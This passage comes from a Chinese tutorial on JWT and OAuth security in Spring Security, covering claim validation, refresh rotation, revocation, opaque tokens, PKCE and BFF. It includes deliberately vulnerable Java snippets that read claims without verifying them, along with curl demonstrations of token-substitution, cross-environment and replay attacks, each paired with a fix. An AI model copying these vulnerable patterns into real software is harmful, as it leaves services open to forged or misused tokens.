   // 顺带: unknown-kid 高频出现 → 可能是轮换期(97节)或攻击探测 → 监控项(139节)
```

---

# 八、JWT Claims 验证

## 58. Registered Claims

- `iss`：签发者。
- `sub`：主体。
- `aud`：目标受众。
- `exp`：过期时间。
- `nbf`：此前不可用。
- `iat`：签发时间。
- `jti`：Token 唯一 ID。

存在字段不代表自动验证，验证器必须明确配置。

实例：“存在≠验证”的最小实验（一个带全部字段但全没验的漏洞实现）。

```java
// ✗ 反面: 解码并读 claims, 但什么都没验(53节已警告的完整版):
SignedJWT jwt = SignedJWT.parse(token);
String sub = jwt.getJWTClaimsSet().getSubject();      // 直接用了!
List<String> aud = jwt.getJWTClaimsSet().getAudience(); // 没验
Date exp = jwt.getJWTClaimsSet().getExpirationTime();   // 读了但没比对时间

// 攻击矩阵(对上面这段代码):
# 改 sub=admin(重签名攻击者做不了, 但…没验签的话可以直接改!) → 提权 ✗
# 拿过期的 Token → exp 读了没比 → 继续用 ✗
# 拿别的签发者的 Token(测试环境的) → iss 没验 → 混环境 ✗

// ✓ 正面: 验证器显式配置(后续 60-64 节逐项展开):
JWTProcessor<SecurityContext> processor = ...
processor.execute(jwt, null);   // 验签+时间+iss(+自己加的 aud/typ) 全绿才返回 claims
```

## 59. 签名验证

必须在使用 claims 前验证签名。只 Base64 解码然后读取角色是严重漏洞。

实例：Spring Security 资源服务器的“验签在链路哪一环”。

```text
94 节流程图的验证位置(竖线标注):
Authorization: Bearer eyJ...
→ BearerTokenAuthenticationFilter
→ JwtAuthenticationProvider
→ JwtDecoder                  ← ① 验签在这里(NimbusJwtDecoder: JWK+算法白名单)
                              ← ② 时间/issuer 校验也在这层(OAuth2TokenValidator)
→ JwtAuthenticationConverter  ← ③ 权限映射: 从"已验证"的 claims 里取 scope
→ SecurityContext             ← Controller 拿到的 Authentication 是 ①②③ 的产物

Controller 侧的正确姿势:
  @AuthenticationPrincipal Jwt jwt   ← 已经过全部验证
  jwt.getSubject()                    ← 安全使用
✗ 反面: 自己 @RequestHeader String auth → Base64 解 payload → 读 role
   (跳过了 ①②③ — 一次"绕过安全框架"的自由发挥就是漏洞)
```

## 60. issuer

验证 `iss` 完全匹配可信签发者，防止接受其他租户/环境签发的 Token。

实例：多环境串门事故与一行配置的修复。

```bash
# 场景: 测试环境的认证服务(staging-auth)签的 Token, 被生产 API 接受了!
# 复现(配置修复前):
curl -i -H 'Authorization: Bearer <staging签发>' https://prod.example.com/api/tasks
# 200 ✗✗✗ — 测试 Token 打穿生产

# 修复(资源服务器):
spring.security.oauth2.resourceserver.jwt.issuer-uri: https://auth.example.com
# 验证器: iss 必须完全匹配 "https://auth.example.com"(大小写/结尾斜杠都算差异)

curl -i -H 'Authorization: Bearer <staging签发>' https://prod.example.com/api/tasks
# 401: "The iss claim is not valid"  ✓
# 多租户场景: iss=租户专属(https://tenantA.auth...) — A 的 Token 进不了 B 的门
```

## 61. audience

验证 `aud` 包含当前 API。为 Service A 签发的 Token 不应被 Service B 接受。

实例：A 服务 Token 打 B 服务的实验（默认不验 aud 的坑）。

```bash
# 反面(默认只验 iss+时间): task-api 的 Token 被别的服务照单全收
curl -i -H 'Authorization: Bearer <签给task-api的>' https://report.example.com/api/reports
# 200 ✗ — report 服务: "iss 对, 签名对 → 欢迎" — 但这 Token 根本不是给我的!

# 修复(Boot 的 audiences 配置或自定义 validator):
spring.security.oauth2.resourceserver.jwt.audiences: task-api
# report 服务配置 audiences: report-api

curl -i -H 'Authorization: Bearer <签给task-api的>' https://report.example.com/api/reports
# 401: "The aud claim is not valid"  ✓
# aud 的本质: Token 的"收件人" — 没写你名字的信不该你拆
```

## 62. exp 与 nbf

拒绝过期和尚未生效 Token。可允许很小 clock skew 处理时钟漂移，但过大窗口会延长攻击者使用时间。

实例：时间边界的三连实验（过期/未生效/时钟容忍）。

```bash
# ① 过期 Token(exp 已过):
curl -i -H 'Authorization: Bearer <exp=昨天>' localhost:8080/api/tasks
# 401 "An error occurred while attempting to decode the Jwt: Jwt expired at ..."

# ② 尚未生效(nbf 在未来 — 测试工具常用):
curl -i -H 'Authorization: Bearer <nbf=明天>' localhost:8080/api/tasks
# 401 "Jwt used before 2026-09-28..."

# ③ clock skew 配置(96节展开): skew 60s → exp 过期 30s 内仍通过
#    skew 的"过大=实质延长有效期": exp=5min 的 Token + skew=30min
#    → 真实可用期 35min(7倍!) — 攻击者偷到的 Token 也多活 30min
```

## 63. iat

可用于判断 Token 是否异常来自未来、是否早于用户密码变更/全局注销时间。它不是单独的过期替代。

实例：iat 的三个正确用法（每个都是一次比较）。

```java
Instant iat = jwt.getIssuedAt();

// 用法① 未来签发检测(时钟异常/伪造):
if (iat.isAfter(Instant.now().plus(Duration.ofMinutes(2))))
    throw new InvalidTokenException("iat in future");     // 服务器时间被穿越?

// 用法② 密码变更后旧 Token 作废(77节用户级撤销):
Instant credentialsChangedAt = users.find(sub).credentialsChangedAt();
if (iat.isBefore(credentialsChangedAt))
    throw new InvalidTokenException("issued before password change");
// 改密码 → 所有"改之前"签发的 Token 全部失效 — 被盗 Token 的杀手锏

// 用法③ 全局注销(80节): logoutAllBefore 同理比较
// ⚠ 不做的事: 拿 iat 当 exp 用("签发后永久有效直到下次对比") — 它没有自然过期语义(62节才是)
```

## 64. jti

可用于撤销列表、重放检测和审计。必须是高熵唯一值，但添加 jti 不会自动防重放。

实例：jti 的两个正确场景 + “不自动防重放”的证明。

```java
// 签发: UUID 即满足高熵唯一
claimsBuilder.jwtID(UUID.randomUUID().toString());

// 场景① Denylist 撤销(76节): 注销时按 jti 拉黑
redis.setex("denylist:" + jwt.getId(), remainingTtl, "1");

// 场景② 审计: 日志/监控用 jti 追踪单枚 Token 的完整旅程
log.info("token used jti={} sub={}", jwt.getId(), jwt.getSubject());
// (注意 124节: 日志记 jti 可以, 记完整 Token 不行 — jti 是可记录的"指纹")
```

```text
"不自动防重放"的实验证明:
同一 Token 带同一 jti 连发 10 次 → 10 次全部 200
→ jti 只是"给了你编号", 比不比、记不记全在你:
   要防重放必须: 服务端记录已见 jti(或 nonce) + 拒绝第二次 —
   这把无状态验证变成了有状态(每请求查库) — 118节讨论的取舍
```

## 65. scope/role

Token 中权限可能在有效期内变旧。高风险权限使用短 Access Token、在线授权检查或 opaque introspection。

实例：撤权延迟的量化（“管理员被撤权后还能删多久”）。

```text
时间线:
T+0    管理员 alice 被撤职(DB: roles 去 ADMIN)
T+0+   alice 手里的 Access Token(scope 含 admin.write) 还有 30 分钟有效期
       → 期间她调 DELETE /api/admin/users/9 → Token 验证通过, scope 里有 admin.write → 200 ✗
T+30   Token 过期 → 刷新时按新权限(scope 无 admin.write) → 后续 403 ✓

三种收紧方案(正文):
方案A 短 Token: access 5min → 撤权最坏延迟 5min(体验: 刷新变频繁)
方案B 在线检查: 高危接口每次查 DB 的 token_version(77节) → 即时生效(牺牲无状态)
方案C opaque: introspection 实时查 → 即时(但每请求网络查询, 81-83节)
→ 按"权限的杀伤力"分层: 普通权限 5min 陈旧可忍;
   admin.write/转账类 → B 或 C — 一个系统可以混合(只有敏感接口在线检查)
```

## 66. 类型和上下文分离

ID Token、Access Token、Refresh Token 不可混用。使用 `typ`、不同 audience、不同签发/验证规则或不同密钥进行隔离，防止令牌替代攻击。

实例：Token 替代攻击与两道隔离（typ + aud 双保险）。

```text
攻击: 拿 OIDC 登录拿到的 ID Token 直接打业务 API
(ID Token 的 aud=前端 client_id; claims 里有用户身份)
无隔离的资源服务器: 验签过, sub 有值 → "欢迎 alice" ✗ 
                  (ID Token 表达的是"认证事件", 不是"API 访问授权"!)

隔离① typ header:
  Access Token: {"typ":"at+jwt"}(RFC 8725 推荐)
  ID Token:     {"typ":"JWT"}
  → 资源服务器验证 typ==at+jwt, 其他类型 401
隔离② aud 互斥:
  AT 的 aud=task-api; IDT 的 aud=front-end-client
  → task-api 的 audiences 校验天然拒绝 IDT(61节机制复用)
→ 双保险缺一不可: 只验 aud 的系统遇到"aud 配置错误"时 typ 是最后一道;
   自家三种令牌(AT/RT/自建)也用同样思路分键/分 aud — 不共享"万能 Token"
```

---

# 九、Access Token 与 Refresh Token

## 67. Access Token

用于访问资源 API，生命周期短，例如数分钟。应包含最少授权信息。资源服务器验证后处理请求。

实例：一枚教学 Access Token 的“体检报告”（每个字段为什么存在）。

```json
{
  "iss": "https://auth.example.com",     ← 60节: 验证来源
  "sub": "user-42",                       ← 身份(最少必要: 不放 username 昵称)
  "aud": "task-api",                      ← 61节: 只给这个 API
  "exp": 1786503600,                      ← +5min(67节: 短命的实现)
  "iat": 1786503300,
  "jti": "b7f3...",                       ← 64节: 撤销/审计的锚
  "scope": "task.read task.write"         ← 最小授权(65节: 需要什么给什么)
}
// 刻意不存在的: roles 全集/昵称/邮箱(52节裸奔) — 资料要详细走 /api/me
```

## 68. Refresh Token

用于向认证服务器换取新 Access Token，不用于调用业务 API。生命周期长，保护要求更高。

实例：两种 Token 的“职责对照表”（谁也替不了谁）。

```text
                Access Token            Refresh Token
出现于          Authorization Header    仅 POST /api/auth/refresh 的 Cookie
被谁验证        各资源服务器            只有认证服务的刷新端点
寿命            5 分钟                  数天~数周(且轮换, 70节)
含权限信息      是(scope)               否(opaque 更常见, 69节)
泄露影响窗口    ≤5min                   到撤销为止 → 存储/传输全加码(71节)
被业务API接受?  ✓                       ✗(资源服务器根本不认识它 — 设计如此)
// 常见误区: "Refresh Token 也是 Bearer, 直接拿去调 API" — 
//   资源服务器: 不认识这个格式/aud → 401 — 两套令牌物理隔离
```

## 69. Refresh Token 应是 JWT 吗

不一定。高熵随机 opaque token 更易撤销和轮换，只在服务端数据库保存哈希/会话记录。JWT Refresh 仍通常需要服务端状态才能安全轮换和撤销。

实例：两种形态的撤销成本对照（为什么教学项目选 opaque）。

```text
需求: 撤销某个设备的 Refresh(79节单设备注销)

opaque 版(本教程 152 节的表结构):
  revoke: UPDATE refresh_sessions SET revoked_at=NOW() WHERE id=?
  验证:  查表(hash 比对 + revoked_at IS NULL) → 拒绝已撤销 ✓ 即时生效

JWT 版:
  撤销只有三条路:
  a) denylist jti(76节全套) — 你绕回了"有状态", JWT 的离线优势没了
  b) 用户级 token_version — 粒度是"全部设备"不是单个(粒度错配)
  c) 等它自然过期 — "撤销"变成"过几天生效" ✗
→ JWT 的价值是"资源服务器离线验证"(67节场景); 
   Refresh 的验证方只有认证服务一家(永远在线) — 离线优势无用武之地,
   却继承了撤销难题 → opaque + 数据库哈希 是自然选择(正文结论的推演)
```

## 70. Token Rotation

每次刷新：

```text
提交 refresh-1
→ 标记 refresh-1 已使用
→ 签发 access-2 + refresh-2
```

旧 Refresh 再次出现可能说明被盗，撤销整个 token family 并要求重新登录。

实例：Rotation + 重用检测的完整时序（含攻击者视角）。

```text
正常流:
T1  客户端: refresh-1 → POST /api/auth/refresh
T2  服务端: 标记 refresh-1.used_at=now, 签发 access-2 + refresh-2
T3  客户端: refresh-2 → 换 access-3 + refresh-3 ...  (链条式)

盗用与检测(攻击者在 T2.5 偷到 refresh-1):
T4  攻击者: 提交 refresh-1
T5  服务端: 查表 → used_at 已非空 → 重用!
    → 撤销整个 family(family_id 下的所有 token)       ← 正文红线
    → 记录安全事件, 通知用户(140节告警)
T6  正版客户端: refresh-2 也失效了 → 401 → 强制重新登录
   (正版"被连坐"是接受的代价: 无法分辨谁是贼, 只能全体回炉)

为什么"旧 token 再现=被盗"(而不是网络重试):
   正常客户端拿到新 token 就用新的; 旧的重现只有两种来源:
   被盗副本 / 客户端 bug — 都值得"熔断"处理
   (要容忍重试: 检测到重用时留 30s 宽限内的幂等返回新对 — 版本文档为准)
```

## 71. Refresh Token 存储

浏览器优先：

- HttpOnly。
- Secure。
- SameSite 合适策略。
- 尽可能窄 Path，例如 `/auth/refresh`。

若 Cookie 自动携带，则刷新端点需要 CSRF 防护。

实例：浏览器端 Refresh Cookie 的全家桶配置。

```http
Set-Cookie: __Host-REFRESH=v1x9kQ...; Path=/api/auth/refresh; Secure; HttpOnly; SameSite=Lax
```

```text
逐属性的岗位(前面各节的合奏):
__Host- 前缀    → 21节: 锁死 Secure+Path=/+无Domain 
                  (注: Path 被锁为 /, 本例改用 __Secure-REFRESH 以便窄Path — 权衡记录)
HttpOnly        → 15节: XSS 读不走(22节"最贵的失窃"被挡)
Secure          → 16节: 只走 HTTPS
SameSite=Lax    → 17节: 跨站 POST 不带 → 部分CSRF缓解(仍需Token, 下行)
Path=/api/auth/refresh → 19节: 业务请求不带它 — 暴露面只剩刷新端点

"Cookie 自动携带 → 刷新端点要 CSRF"(正文最后句):
刷新是修改性操作(旧token作废+新token生效) — 恶意页强刷受害者会话=骚扰;
按 47节 SPA 配置, /api/auth/refresh 与业务接口同一套 CSRF Token ✓
```

## 72. Access Token 存储

常见安全方案：

- BFF：浏览器只有 HttpOnly Session Cookie，BFF 在服务端管理 Token。
- HttpOnly Cookie：需处理 CSRF。
- 仅内存：页面刷新丢失，配合 HttpOnly Refresh Cookie。

不推荐 localStorage 长期保存 Bearer Token。

实例：三种方案的一个工作日对照（刷新页面/被 XSS/被盗后）。

```text
                BFF            HttpOnly Cookie AT   仅内存 + HttpOnly RT
页面刷新        Session 在, 一切照常  Cookie 在, 一切照常  AT 丢失 → silent refresh 重建
XSS 偷 Token    偷不到(在 BFF 服务端) 偷不到(HttpOnly)    偷不到(内存也要靠 XSS 实时读 — 难)
XSS 借身份发请求  可以(会话同源)      可以                  可以 — 三方案都防不了这个(15节)
架构成本        多一层 BFF+Session+CSRF  CSRF 全套          前端刷新逻辑(单飞, 146节)
localStorage    — 22节实验: 一次 XSS = AT+RT 双双出逃, 数天有效 ✗✗✗
// 选型速记: 企业 SPA 且有网关 → BFF; 简单同源 SPA → HttpOnly Cookie AT;
//          移动 App(无 Cookie 语义) → 安全存储 + 内存 AT + RT 存系统 keystore
```

## 73. Token 生命周期

根据风险确定：Access 短、Refresh 较长并轮换、绝对登录上限、空闲上限。不要用数月 Access Token 换取“方便”。

实例：三档业务的三套参数（生命周期是风险函数）。

```text
业务档          Access    Refresh(轮换)   Absolute上限   备注
内部工具        30min     8h             8h(工作日)    撤权延迟容忍高
普通消费应用     15min     30天            30天          65节: 权限陈旧≤15min
高敏感(支付/管理) 5min      2h             12h           +敏感操作二次认证(27节)

"数月 Access 换方便"的账(反面):
  Access 90天 → 撤权/改密/注销平均延迟 45天(65节窗口 × 90/2)
  → 一次 Token 泄露 = 一季度裸奔 → "方便"的价格表必须先看这行
```

---

# 十、JWT 撤销与注销

## 74. JWT 的状态权衡

自包含 Access Token 在过期前通常可离线验证。签发后想立即撤销，就需要引入状态或缩短寿命。

实例：把权衡画成一张“注销后还能用多久”的决策树。

```text
需求: 用户点"退出登录", Access Token 立刻失效? →

Q1: 等 5 分钟自然过期可接受吗?
  是 → 方案: 短 Access(75节) + 停止刷新(撤销 Refresh) — 完事, 零状态
  否 ↓
Q2: 能接受每请求查一次 Redis/DB 吗?
  是 → Denylist(76节) 或 token_version(77节) — 在线检查
  否 → 矛盾: "立即失效"与"离线验证"物理不兼容 — 回 Q1 谈业务
Q3: 是"单设备注销"还是"全部设备"?
  单设备 → 79节: 只撤该设备 Refresh Family(最常用组合: 单设备75节方案)
  全部 → 80节: token_version 一刀切

// 教学结论预演: 大多数产品 = "单设备注销走 75 节, 改密码/封号走 80 节"
//   — 状态只加在"低频高敏"事件上, 日常注销用时间自然消解
```

## 75. 短 Access Token

最简单：注销后停止刷新，已有 Access 最多继续有效几分钟。是否可接受取决于业务风险。

实例：纯“短 Token”方案的注销时序（零状态成本的优雅）。

```text
T0    用户点退出:
      ① 撤销 Refresh Family(69节 opaque: UPDATE revoked_at) — 唯一的服务端动作
      ② 清 Cookie(31节双动作)
      ③ 已发出的 Access(还有 3 分钟) — 什么都不做
T+0~3min  该 Access 仍能调 API(若无在线检查)
T+3min    exp 到 → 401
T+4min    客户端尝试 silent refresh → Refresh 已撤销 → 跳登录页 ✓
      → "注销生效延迟 = 剩余 exp ≤ 5min"

风险定价(正文"取决于业务"):
  阅读/评论类: 5min 陈旧可忍 → 此方案完美
  支付类: 5min 内被盗机还能转账 → 升级 Q2(denylist/version)
实现成本对比: 本方案 0 行在线检查代码; denylist 每请求 +1 次 Redis —
             "简单方案先满足 80% 场景"的典范
```

## 76. Denylist

按 jti 保存到 Redis，TTL 等于剩余有效期。每次请求额外查询 Redis，降低无状态优势，并要求高可用。

实例：Denylist 的完整实现（注销→拉黑→拦截三段）。

```java
@Component
public class JwtDenylist {
    private final StringRedisTemplate redis;

    // ① 注销时: 拉黑当前 Access(jti 为键, 剩余寿命为 TTL — 自动清扫)
    public void revoke(Jwt jwt) {
        long remaining = jwt.getExpiresAt().getEpochSecond()
                - Instant.now().getEpochSecond();
        if (remaining <= 0) return;                         // 已过期的无需拉黑
        redis.opsForValue().set("denylist:" + jwt.getId(), "1",
                Duration.ofSeconds(remaining));             // 过期自动消失(不留垃圾)
    }

    // ② 每请求检查(挂进 OAuth2TokenValidator, 95节):
    public boolean isRevoked(Jwt jwt) {
        return Boolean.TRUE.equals(redis.hasKey("denylist:" + jwt.getId()));
    }
}
```

```bash
# ③ 验证:
curl -i -H 'Authorization: Bearer <登录>' localhost:8080/api/tasks   # 200
# 调用注销(带同一 Token) → 拉黑
redis-cli TTL denylist:b7f3...       # (integer) 297 — 剩余寿命
curl -i -H 'Authorization: Bearer <同上>' localhost:8080/api/tasks
# 401 (custom validator 拒绝) ✓
# 成本账(正文): 每请求 +1 次 Redis(≈0.5ms) — "无状态优势"打折;
#              Redis 挂 → 检查失败 → fail 策略?(34节同款: 宁可拒绝不放过)
```

## 77. 用户级版本/时间

数据库或 Redis 保存：

- tokenVersion。
- credentialsChangedAt。
- logoutAllBefore。

验证 iat/version 以实现全端注销。仍需要在线查询或缓存。

实例：tokenVersion 的完整闭环（三个触发点 + 验证器接入）。

```sql
ALTER TABLE users ADD COLUMN token_version INT NOT NULL DEFAULT 0;
-- 签发时把当前版本写进 Token: claims.put("tv", user.tokenVersion())
```

```java
// 三个"版本推进"触发点:
// ① 改密码:  UPDATE users SET token_version=token_version+1, credentials_changed_at=NOW()
// ② 全设备注销: UPDATE users SET token_version=token_version+1
// ③ 封禁:    status='BANNED'(检查器另查)

// 验证器(每请求, 带短缓存削减 DB 压力):
@Component
public class TokenVersionValidator {
    private final LoadingCache<String, Integer> versionCache = Caffeine.newBuilder()
            .expireAfterWrite(Duration.ofSeconds(30))       // 30s 缓存: 即时性≈30s
            .build(userId -> users.findTokenVersion(userId));

    public void validate(Jwt jwt) {
        int current = versionCache.get(jwt.getSubject());
        int tokenVersion = jwt.getClaimAsString("tv") == null ? -1
                : Integer.parseInt(jwt.getClaim("tv").toString());
        if (tokenVersion != current) {
            throw new InvalidBearerTokenException("token version stale");  // 401
        }
    }
}
```

```text
粒度对照(vs 76节 denylist):
denylist:       单枚 Token(注销这一台的这个 access)
token_version:  该用户全部 Token(改密/全注销) — iat/version 比对(63节用法②③)
缓存代价:       30s 缓存 → "全注销"最坏延迟 30s — 通常可接受
```

## 78. Key Rotation

定期生成新签名密钥，JWK Set 同时发布当前和过渡公钥。旧 Token 过期后移除旧公钥。

紧急私钥泄露时必须撤销旧 key，导致所有相关 Token 立即失效并重新登录。

实例：一次计划内轮换的完整日程（含紧急场景对照）。

```text
== 计划内轮换(Access 5min, 季度一次) ==
D-1  生成 key-2026-04 → JWK Set 发布 [key-2026-01(旧), key-2026-04(新)]   ← 先发公钥!
D0   签发端开始只用新 key 签(旧 key 停止签发)
D0+5min  存量旧 Token 全部自然过期
D+1  JWK Set 移除 key-2026-01 → 资源服务器的公钥缓存随之收敛
(若 Access 是 30 天 → 过渡期 = 30 天! 短 Token 让轮换日程从月级变天级)

== 紧急轮换(私钥泄露) ==
T0   发现泄露: JWK Set 立即移除旧 kid → 资源服务器对旧 Token 验签失败 → 全量 401
T0+  所有用户强制重新登录(登录流用新 key) — 正文"全部失效"的体验面
     代价: 全站闪断一次; 不做: 泄露私钥可伪造任意用户(直到旧 Token 全过期)
     → 紧急预案应预先演练(120节): "撤 key"按钮+公告文案+登录洪峰容量
```

## 79. 单设备注销

每个 Refresh Session 有独立 family/session ID。注销某设备只撤销其 Refresh Family；Access Token 是否即时失效按风险策略决定。

实例：设备列表 × 注销的表级实现（30 节 Session 版的 JWT 对偶）。

```sql
-- 152 节表的"单设备"语义:
-- family_id = 一次登录的整条轮换链(70节); session 维度即设备维度
SELECT id, family_id, device_info, created_at, revoked_at
FROM refresh_sessions WHERE user_id = 42 AND revoked_at IS NULL;
-- | id | family_id | device_info        |
-- | 11 | f-001     | Chrome/Windows     |
-- | 17 | f-002     | Safari/iPhone      |      ← 两台设备两个 family
```

```java
// "退出 Safari/iPhone"(family f-002):
public void logoutDevice(String username, long sessionId) {
    // ① 找到该会话的 family:
    String familyId = sessions.findFamily(sessionId, username);   // 校验属主!
    // ② 撤销整条链(f-002 下所有代 Token, 含当前与历史):
    sessions.revokeFamily(familyId);
    // ③ Chrome(f-001) 完全不受影响 ✓
    // ④ 该设备的存量 Access: 按 74 节决策树 — 默认等 5min(75节)
}
// 攻击面对照: 只偷到 iPhone 的 refresh → 撤 f-002 → 贼被清, 你在电脑上无感
```

## 80. 全部注销

撤销用户所有 Refresh Family，并更新 logoutAllBefore/tokenVersion。防空登录应触发全局失效。

实例：三个触发器与一段事务（全注销的最小正确实现）。

```java
@Transactional
public void logoutEverywhere(long userId) {
    // ① 断所有设备的刷新链:
    int revoked = sessions.revokeAllFamilies(userId);
    // ② 推进版本 → 存量 Access 全部失效(77节验证器比对):
    users.bumpTokenVersion(userId);
    users.setLogoutAllBefore(userId, Instant.now());
    // ③ 审计与通知:
    audit.record("LOGOUT_ALL", userId, Map.of("familiesRevoked", revoked));
    notify.push(userId, "您的账号已在所有设备退出");
}
// 触发器(正文):
//  a) 用户主动"退出所有设备"(安全设置页)
//  b) 改密码(10/63节: credentialsChangedAt 同时推进)
//  c) 管理员封禁(status=BANNED → 验证器在版本检查外再查状态)
// 验收(134节测试): 触发后 — 各设备 refresh 全 401; 存量 access 全 401(版本) ✓
```

---

# 十一、Opaque Token

## 81. 什么是 Opaque Token

随机无意义字符串，资源服务器通过认证服务器 introspection 或共享存储查询其状态和权限。

实例：一枚 opaque Token 的样子与 introspection 电文。

```text
opaque access token(对客户端完全不透明):
  "mF_9.B5f-4.1JqM" — 高熵随机串, 解码不出任何东西(51节的反面)

资源服务器收到后(每请求):
POST https://auth.example.com/introspect
Authorization: Basic aWQ6c2VjcmV0        ← 资源服务器自己的客户端凭据!
Content-Type: application/x-www-form-urlencoded

token=mF_9.B5f-4.1JqM&token_type_hint=access_token

响应:
{"active":true, "sub":"user-42", "scope":"task.read",
 "client_id":"web-app", "exp":1786503600}       ← claims 从认证服务实时来
// "active":false → 撤销/过期 — 即时感知(这是 opaque 的全部卖点)
```

## 82. 优点

- 容易即时撤销。
- 客户端看不到 Claims。
- 权限可实时更新。
- Token 较短。

实例：四个优点各自的“对应 JWT 痛点”。

```text
优点                    JWT 的对应痛点(前文编号)          opaque 的实现
即时撤销                74-77节全章的状态难题            DELETE/标记一行, 下次查询即失效
客户端看不到 Claims     52节 payload 裸奔(隐私)           本体是随机串 — 无物可看
权限实时更新            65节"撤权最坏等 exp"              introspection 返回的是当下权限
Token 短               JWT 三段动辄 800+ 字节            ~20 字符(报文/日志友好)
// 四个优点 = 一个根源: 状态在服务端 → 服务端说了算
```

## 83. 缺点

- 每次请求可能需要网络查询。
- 认证服务/缓存成为关键依赖。
- 需要缓存与一致性设计。

实例：introspection 的延迟账与缓存的两难（一个真实数字表）。

```text
每请求成本(无缓存):
  本地 introspection 往返 ≈ 3ms; 跨可用区 ≈ 8ms
  10,000 QPS × 8ms = 80 个并发在途查询 — 认证服务成为流量镜像!

加缓存(60s TTL):
  查询量降 ~99%; 代价:
  ① 撤销延迟 ≤ 60s("即时撤销"卖点打折 — 与 77节缓存的同款权衡)
  ② 缓存节点的一致性: 多实例缓存各自过期 → 不同节点对同一 token 不同结论(≤TTL 窗口)
  ③ 关键依赖升级: 认证服务挂 → 缓存期后全站 401(34节 fail-closed 再现)

缓存 TTL 的定位: 5~60s 之间按"撤销容忍度"选 — 
  opaque 的"即时"与缓存的"省"是滑动标尺, 没有 免费午餐
```

## 84. JWT vs Opaque

JWT 适合离线验证、低耦合和大量资源服务器；Opaque 适合强撤销、实时状态和集中控制。不要因为 JWT 流行就默认使用。

实例：三个真实场景的选型推演（把结论用成流程）。

```text
场景A: 开放平台, 100 个第三方接入的 API
  关键词: 资源服务器多且不可控 → JWT(公钥自验, 不需要它们每次来问)

场景B: 内部微服务, 权限变动频繁(组织架构月月调)
  关键词: 撤权即时性 → opaque + 共享缓存(83节成本可控, 内网往返便宜)

场景C: 混合(最常见): 浏览器 SPA + BFF + 微服务
  → BFF 对内请求: opaque(集中控) ; 微服务间: BFF 换发的短 JWT(边界内自验)
  → "二选一"多数时候是伪问题 — 分边界各用所长

决策三问: ① 验证方多且要独立吗? →JWT  ② 撤销即时是硬需求吗? →opaque
         ③ 两者都要? → 分层(场景C)或 JWT+短TTL+版本(75+77节)
```

---

# 十二、OAuth 2.0 与 OIDC 边界

## 85. OAuth 2.0

OAuth 是授权框架，定义客户端如何获得 Access Token 访问资源。它不等于“JWT 登录”。Access Token 可以是 JWT 或 opaque。

实例：一段被误解的“OAuth 登录”用语的纠正对照。

```text
口语: "我们用 OAuth 登录"
准确: "我们用 OAuth 的 Authorization Code 流程, 让用户授权我们的应用(client)
       访问其在资源服务器上的数据; 认证动作发生在授权服务器(或其背后的 IdP)"

三件事的澄清(50节岗位②的展开):
① OAuth 解决的是"授权委托"(用户同意把权限给 app), 不是"认证协议"
② "Login with Google" = OIDC(86节) 在 OAuth 之上的身份层 — 没有 OIDC,
   标准 OAuth 拿到的 Token 里并不保证有"可信任的用户身份"
③ Access Token 格式(JWT/opaque)是部署选择, 协议不规定 — 84节选型照常
```

## 86. OpenID Connect

OIDC 在 OAuth 2.0 上增加身份层，ID Token 表示认证事件和用户身份。ID Token 供 Client 使用，不能默认当业务 API Access Token。

实例：一次“Login with Google”的三方电文（谁拿到什么 Token）。

```text
用户在 Google 完成授权码流程后, 前端/BFF 收到两样东西:
① ID Token(JWT, aud=我们的 client_id):
   {"iss":"https://accounts.google.com","sub":"google-user-987",
    "aud":"my-app-client-id","nonce":"n-123","email":"..."}
   用途: 我的 app 验证它 → 确认"这位是 google-user-987" → 建立我方登录态
   它是"认证事件的收据", 收件人是我(client), 与业务 API 无关(66节隔离)

② Access Token(aud=Google API 或换不到):
   用途: 调 Google 的资源(读用户资料) — 不是调"我自己的业务 API"的

高频错误: 把 ① 直接当 Bearer 打自己的 /api → 
   资源服务器正确配置(aud/typ)会拒绝(66节实验) — 
   正确姿势: 用 ① 在我方换发我方的会话/Token(常见于 BFF, 89节)
```

## 87. 角色

- Resource Owner：用户。
- Client：请求授权的应用。
- Authorization Server：认证并发 Token。
- Resource Server：验证 Access Token 并提供 API。

实例：task-api 生态的四角色落位表。

```text
角色                本教程中的实体                     关键动作
Resource Owner     用户 alice                        点"授权"按钮
Client             task-web(前端/BFF)                发起授权码请求, 保管 client 凭据
Authorization Server auth.example.com                 验用户/发 code/换 token/发 JWKS
Resource Server    task-api(localhost:8080)           验 Access Token, 提供业务

电文中的一一对应:
GET /oauth2/authorize?client_id=task-web&redirect_uri=... ← Client 发起
302 Location: https://task-web/cb?code=x7f...            ← AS 发码(经用户浏览器)
POST /oauth2/token (code=x7f..., client_secret=...)       ← Client 后台换 Token
GET /api/tasks (Authorization: Bearer ...)                ← RS 验 Token 服务业务
```

## 88. Authorization Code + PKCE

现代浏览器/移动客户端通常使用 Authorization Code + PKCE，避免隐式流和客户端存储长期秘密。不要自行设计第三方登录协议。

实例：PKCE 的一次完整握手（三段值如何防截获 code）。

```text
== PKCE(RFC 7636, 教学简化) ==
① 客户端本地生成: code_verifier = 随机43-128字符
                          code_challenge = BASE64URL(SHA256(verifier))
② /oauth2/authorize?...&code_challenge=<challenge>&code_challenge_method=S256
③ AS 记住 challenge, 发 code
④ POST /oauth2/token: code + code_verifier=<明文 verifier>
⑤ AS: SHA256(verifier)==之前存的 challenge? ✓ 才发 Token

防的攻击(授权码拦截):
恶意 App 抢到回调里的 code → 拿着 code 去 /token 换 → 
  它没有 verifier → 步骤⑤失败 → code 是废纸 ✓
→ 公共客户端(SPA/App, 存不住 client_secret)的安全基石 — 
  "verifier 只在换 Token 那一刻出现一次" = 挑战-应答式自证
```

## 89. BFF

Backend for Frontend 在服务端完成 OAuth/OIDC，浏览器只持安全 Session Cookie。Token 留在服务端，显著降低浏览器 Token 窃取面，但引入 Session/CSRF 和 BFF 运维。

实例：BFF 的一天（对比直连模式的三个场景）。

```text
== 直连模式(浏览器自己跑 OAuth, Token 在前端) ==
浏览器: 持 AT(RT in storage) → 调 task-api
风险面: 22节实验(XSS 整仓搬家) + 113节 CORS 全套配置

== BFF 模式 ==
浏览器 ──Session Cookie──> BFF(task-web 服务端) ──Bearer──> task-api
         (第4-6章全套保护)              (Token 只活在这里)

场景对比:
刷新页面:  BFF: Session 在 → 静默续期, 用户无感
被 XSS:    BFF: 偷不到 Token(在服务端); 会话攻击面=Session 模式(15节"借用"仅存)
第三方 API: BFF: 换 JWKS/签名/refresh 全是服务端标准操作(无 CORS 泄露面)
代价:      BFF 要管 Session(Redis)+CSRF+自身可用性 — 第4章整章技能复用
// 定位一句话: 把"浏览器保管凭据"的所有难题, 换成"服务端 Session"的已知难题
```

---

# 十三、Spring Security JWT 资源服务器

## 90. 依赖

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
